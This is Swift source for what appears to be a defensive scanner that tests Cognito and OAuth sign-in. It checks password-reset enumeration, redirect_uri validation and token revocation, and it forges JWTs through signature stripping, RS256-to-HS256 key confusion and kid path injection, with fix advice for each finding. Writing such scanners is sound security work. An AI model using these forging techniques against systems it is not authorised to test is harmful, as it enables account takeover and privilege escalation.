import Foundation
import CryptoKit

// Authentication and token attacks.
// Anonymous (no accounts needed, nothing created):
//   - password-reset enumeration with a made-up user (no email is sent for a user that doesn't exist)
//   - OAuth / hosted-UI redirect_uri validation and implicit-flow exposure
// With a test account:
//   - the API must reject: a payload changed under the real signature, a stripped signature,
//     RS256→HS256 key confusion signed with your issuer's PUBLIC key, kid path injection with an empty key
//   - token lifetime, and whether tokens still work after the user signs out (signs out the test user only)

enum JWTForge {
    static func b64url(_ d: Data) -> String {
        d.base64EncodedString().replacingOccurrences(of: "+", with: "-").replacingOccurrences(of: "/", with: "_").replacingOccurrences(of: "=", with: "")
    }
    static func b64urlDecode(_ s: String) -> Data? {
        var b = s.replacingOccurrences(of: "-", with: "+").replacingOccurrences(of: "_", with: "/")
        while b.count % 4 != 0 { b += "=" }
        return Data(base64Encoded: b)
    }
    static func json(_ o: J) -> String { b64url((try? JSONSerialization.data(withJSONObject: o, options: [.sortedKeys])) ?? Data()) }
    static func parts(_ t: String) -> (J, J, String)? {
        let p = t.split(separator: ".", omittingEmptySubsequences: false).map(String.init)
        guard p.count == 3, let h = b64urlDecode(p[0]).flatMap({ try? JSONSerialization.jsonObject(with: $0) as? J }),
              let b = b64urlDecode(p[1]).flatMap({ try? JSONSerialization.jsonObject(with: $0) as? J }) else { return nil }
        return (h, b, p[2])
    }
    static func hs256(_ header: J, _ payload: J, key: Data) -> String {
        let input = json(header) + "." + json(payload)
        let mac = HMAC<SHA256>.authenticationCode(for: Data(input.utf8), using: SymmetricKey(data: key))
        return input + "." + b64url(Data(mac))
    }

    // DER / PEM for an RSA public key from a JWK (n, e) - what an attacker feeds into HS256 key confusion.
    static func der(_ tag: UInt8, _ content: Data) -> Data {
        var out = Data([tag])
        let n = content.count
        if n < 0x80 { out.append(UInt8(n)) }
        else {
            var len = Data(); var x = n
            while x > 0 { len.insert(UInt8(x & 0xff), at: 0); x >>= 8 }
            out.append(0x80 | UInt8(len.count)); out.append(len)
        }
        out.append(content)
        return out
    }
    static func derInt(_ d: Data) -> Data {
        var v = d
        while v.count > 1 && v.first == 0 { v.removeFirst() }
        if let f = v.first, f & 0x80 != 0 { v.insert(0, at: 0) }
        return der(0x02, v)
    }
    static func pems(n: String, e: String) -> [Data] {
        guard let nd = b64urlDecode(n), let ed = b64urlDecode(e) else { return [] }
        let rsaKey = der(0x30, derInt(nd) + derInt(ed))
        let algo = der(0x30, Data([0x06, 0x09, 0x2A, 0x86, 0x48, 0x86, 0xF7, 0x0D, 0x01, 0x01, 0x01, 0x05, 0x00]))
        let spki = der(0x30, algo + der(0x03, Data([0x00]) + rsaKey))
        func pem(_ label: String, _ body: Data) -> String {
            let b = body.base64EncodedString()
            let lines = stride(from: 0, to: b.count, by: 64).map { i -> String in
                let s = b.index(b.startIndex, offsetBy: i), e2 = b.index(s, offsetBy: min(64, b.count - i))
                return String(b[s..<e2])
            }
            return "-----BEGIN \(label)-----\n" + lines.joined(separator: "\n") + "\n-----END \(label)-----\n"
        }
        let p1 = pem("PUBLIC KEY", spki), p2 = pem("RSA PUBLIC KEY", rsaKey)
        return [Data(p1.utf8), Data(p1.dropLast().utf8), Data(p2.utf8), spki]
    }
}

extension Attacks {
    // MARK: anonymous sign-in flows

    func signInFlows() async {
        // Password-reset enumeration: ForgotPassword for a user that can't exist (sends nothing).
        for (pool, client, _) in poolClientPairs().prefix(3) {
            let ghost = r.stealth?.probeEmail() ?? "danielsecurity-probe-\(Int.random(in: 1000...9999))@example.invalid"
            let (_, err) = await outsider(["cognito-idp", "forgot-password", "--client-id", client, "--username", ghost], region: Attacks.region(of: pool))
            if err.contains("UserNotFoundException") {
                r.attempt("auth.reset_enum", pool, .worked, "Password reset for a made-up email → 'user does not exist'")
                attack("attack.auth.reset_enum", "Password reset reveals which emails have accounts", .medium, pool,
                       ev: "ForgotPassword for a made-up address returned UserNotFoundException",
                       fix: "Set PreventUserExistenceErrors = ENABLED on the app client so reset, sign-in and confirm return the same response for unknown users.",
                       path: [PathStep("Read the app client from the app", client), PathStep("Request a reset for any email", "the error says whether the account exists")])
            } else if err.isEmpty || err.contains("LimitExceeded") || err.contains("InvalidParameter") || err.contains("NotAuthorized") {
                r.attempt("auth.reset_enum", pool, .blocked, "Password reset doesn't reveal whether an account exists")
            }
        }
        // OAuth / hosted UI: does the sign-in page hand codes or tokens to someone else's site?
        let clients = ctx.all(.appClient).map { $0.value }
        for d in ctx.all(.oauthDomain).prefix(3) {
            for client in clients.prefix(3) {
                var tested = 0, accepted: [String] = []
                for cb in ["https://example.org/callback", "http://localhost:3000/", "http://localhost/", "https://\(d.value).example.org/"] {
                    guard budget(), let u = URL(string: "https://\(d.value)/oauth2/authorize?response_type=code&client_id=\(client)&redirect_uri=\(Attacks.encode(cb))&scope=openid") else { continue }
                    tested += 1
                    let res = await http.fetch(u, timeout: 10)
                    let loc = res.headers["location"] ?? ""
                    if let st = res.status, (300...399).contains(st), !loc.contains("redirect_mismatch"), !loc.contains("error=") {
                        accepted.append(cb)
                    } else if res.status == 200 && !res.text.contains("redirect_mismatch") && res.text.lowercased().contains("password") {
                        accepted.append(cb)
                    }
                }
                guard tested > 0 else { continue }
                if accepted.contains(where: { !$0.contains("localhost") }) {
                    attack("attack.auth.oauth_redirect", "Sign-in will send login codes to a site you don't own", .critical, d.value,
                           ev: "redirect_uri accepted: \(accepted.joined(separator: ", "))",
                           fix: "List only exact, HTTPS callback URLs you own on the app client (no wildcards, no shared domains). Use PKCE for public clients.",
                           refs: ["https://datatracker.ietf.org/doc/html/rfc9700"],
                           path: [PathStep("Build a sign-in link", "with redirect_uri pointing at the attacker"), PathStep("Victim signs in", "their authorization code goes to the attacker")])
                } else if !accepted.isEmpty {
                    attack("attack.auth.oauth_localhost", "Production sign-in accepts localhost callbacks", .medium, d.value,
                           ev: "redirect_uri accepted: \(accepted.joined(separator: ", "))",
                           fix: "Remove localhost callback URLs from the production app client; use a separate dev client.",
                           path: [PathStep("Sign-in link with redirect_uri=localhost", "accepted - a malicious local app or extension can receive codes")])
                }
                // Implicit flow puts tokens in the URL.
                if budget(), let u = URL(string: "https://\(d.value)/oauth2/authorize?response_type=token&client_id=\(client)&redirect_uri=\(Attacks.encode("https://example.org/callback"))") {
                    let res = await http.fetch(u, timeout: 10)
                    if let loc = res.headers["location"], !loc.contains("unauthorized_client"), !loc.contains("error=") , res.status.map({ (300...399).contains($0) }) == true {
                        attack("attack.auth.implicit", "Implicit OAuth flow is enabled", .low, d.value,
                               fix: "Disable the implicit grant; use authorization code + PKCE.",
                               path: [PathStep("response_type=token", "accepted - tokens travel in URLs and browser history")])
                    }
                }
                r.attempt("auth.oauth", d.value, accepted.isEmpty ? .blocked : .worked,
                          accepted.isEmpty ? "Unregistered redirect_uri values were rejected" : "Accepted: \(accepted.joined(separator: ", "))")
            }
        }
    }
}

extension TestAccounts {
    // MARK: token attacks with a real test-user token

    func tokenAttacks(A: Session, urls: [URL]) async {
        // A route that needs a login and accepts A's token.
        var probe: (URL, String)?
        for u in urls.prefix(40) {
            guard a.budget() else { break }
            let anon = await a.http.fetch(u, timeout: 10)
            guard anon.status == 401 || anon.status == 403 else { continue }
            for tok in [A.idToken, A.access] where !tok.isEmpty {
                if (await a.http.fetch(u, headers: ["Authorization": "Bearer \(tok)"], timeout: 10)).status == 200 { probe = (u, tok); break }
            }
            if probe != nil { break }
        }
        guard let (url, token) = probe, let (header, payload, sig) = JWTForge.parts(token) else {
            a.r.attempt("auth.tokens", "-", .skipped, "No route both requires a login and accepts the test user's token, so forged tokens couldn't be tried")
            return
        }
        let path = url.path
        var accepted: [(String, String)] = []
        func tryToken(_ label: String, _ t: String, _ why: String) async {
            guard a.budget() else { return }
            let res = await a.http.fetch(url, headers: ["Authorization": "Bearer \(t)"], timeout: 10)
            if res.status == 200 { accepted.append((label, why)) }
        }
        var tampered = payload
        tampered["cognito:groups"] = ["admin"]
        tampered["custom:role"] = "admin"
        await tryToken("payload changed, original signature", JWTForge.json(header) + "." + JWTForge.json(tampered) + "." + sig,
                       "The signature isn't checked at all - anyone can edit their token")
        await tryToken("signature removed", JWTForge.json(header) + "." + JWTForge.json(tampered) + ".",
                       "A token with an empty signature is accepted")
        // RS256 -> HS256 confusion with the server's PUBLIC key, from wherever an attacker would find it
        var keys: [Data] = []
        let origin = ReconContext.origin(of: url)
        var jwksURLs = [origin + "/.well-known/jwks.json", origin + "/jwks.json"]
        if let iss = payload["iss"] as? String { jwksURLs.insert(iss + "/.well-known/jwks.json", at: 0) }
        if let oidc = parseJSON((await a.http.fetch(URL(string: origin + "/.well-known/openid-configuration")!, timeout: 8)).text) as? J, let j = oidc.str("jwks_uri") { jwksURLs.insert(j, at: 0) }
        for ju in jwksURLs where keys.isEmpty {
            guard let u = URL(string: ju), a.budget() else { continue }
            let list = ((parseJSON((await a.http.fetch(u, timeout: 8)).text) as? J)?.a("keys")) ?? []
            if let k = list.first(where: { $0.s("kid") == header.s("kid") }) ?? list.first(where: { $0.s("kty") == "RSA" }) {
                keys = JWTForge.pems(n: k.s("n"), e: k.s("e"))
            }
        }
        if keys.isEmpty {
            for p in ["/jwt.pub", "/public.pem", "/publickey.pem", "/public_key.pem", "/jwtRS256.key.pub", "/encryptionkeys/jwt.pub", "/keys/jwt.pub", "/keys/public.pem"] {
                guard let u = URL(string: origin + p), a.budget() else { continue }
                let t = (await a.http.fetch(u, timeout: 8)).text
                if t.contains("-----BEGIN") && t.contains("PUBLIC KEY") {
                    let trimmed = t.trimmingCharacters(in: .whitespacesAndNewlines)
                    keys = [Data(t.utf8), Data((trimmed + "\n").utf8), Data(trimmed.utf8)]
                    a.r.note("Recon: found a public signing key at \(p)")
                    break
                }
            }
        }
        if !keys.isEmpty {
            var h = header; h["alg"] = "HS256"
            for (i, k) in keys.enumerated() {
                await tryToken("RS256→HS256 key confusion (key format \(i + 1))", JWTForge.hs256(h, tampered, key: k),
                               "The server verifies HS256 using its RSA public key as the secret - anyone can mint tokens")
                if !accepted.isEmpty { break }
            }
        }
        var kh = header; kh["alg"] = "HS256"; kh["kid"] = "../../../../../../../../dev/null"
        await tryToken("kid path injection, empty key", JWTForge.hs256(kh, tampered, key: Data()), "The key ID is used as a file path - an empty key signs valid tokens")

        if let (label, why) = accepted.first {
            a.attack("attack.auth.jwt_forgery", "API accepts forged login tokens on \(path) (\(label))", .critical, url.absoluteString,
                     ev: "\(why). Forms accepted: \(accepted.map { $0.0 }.joined(separator: "; "))",
                     fix: "Verify every token with a maintained library (aws-jwt-verify, jose), pin the algorithm to RS256, fetch keys only from your issuer's JWKS, ignore kid/jku/x5u as paths or URLs, and check iss, aud/client_id, token_use and exp. An API Gateway JWT/Cognito authorizer does this for you.",
                     refs: ["https://portswigger.net/web-security/jwt"],
                     path: [PathStep("Log in once as an ordinary user", "get a real token"), PathStep("Edit it to claim admin", label), PathStep("GET \(path)", "200 - accepted")])
        }
        a.r.attempt("auth.tokens", path, accepted.isEmpty ? .blocked : .worked,
                    accepted.isEmpty ? "Tampered, unsigned, key-confusion and kid-injection tokens were all rejected" : "Accepted: \(accepted.map { $0.0 }.joined(separator: "; "))")

        // Lifetime
        if let exp = payload["exp"] as? Double, let iat = payload["iat"] as? Double, exp - iat > 12 * 3600 {
            a.attack("attack.auth.long_tokens", "Login tokens stay valid for \(Int((exp - iat) / 3600)) hours", .low, url.host ?? "",
                     fix: "Keep access/ID tokens to an hour or less and use refresh tokens (with rotation) for longer sessions.",
                     path: [PathStep("Steal one token", "from a log, a device or a proxy"), PathStep("Use it", "for \(Int((exp - iat) / 3600)) hours")])
        }

        // Still valid after sign-out? (signs out the test user only)
        guard !A.access.isEmpty, let pool = a.ctx.all(.userPool).first?.value else { return }
        let (ok, _) = await a.outsider(["cognito-idp", "global-sign-out", "--access-token", A.access], region: Attacks.region(of: pool))
        guard ok != nil else { return }
        try? await Task.sleep(nanoseconds: 2_000_000_000)
        let after = await a.http.fetch(url, headers: ["Authorization": "Bearer \(token)"], timeout: 10)
        if after.status == 200 {
            a.attack("attack.auth.no_revocation", "Tokens keep working after the user signs out", .medium, url.absoluteString,
                     ev: "Signed test user A out everywhere (GlobalSignOut); \(path) still accepted the old token",
                     fix: "Stolen tokens can't be cut off. Check revocation for sensitive routes (Cognito: verify against GetUser or enable token revocation and use the access token with a Cognito authorizer), and keep token lifetimes short.",
                     path: [PathStep("Steal a token", "from a lost phone or a log"), PathStep("Victim signs out / changes password", "-"), PathStep("Use the token", "still accepted")])
            a.r.attempt("auth.revocation", path, .worked, "Old token accepted after sign-out")
        } else {
            a.r.attempt("auth.revocation", path, .blocked, "Old token refused after sign-out")
        }
    }
}
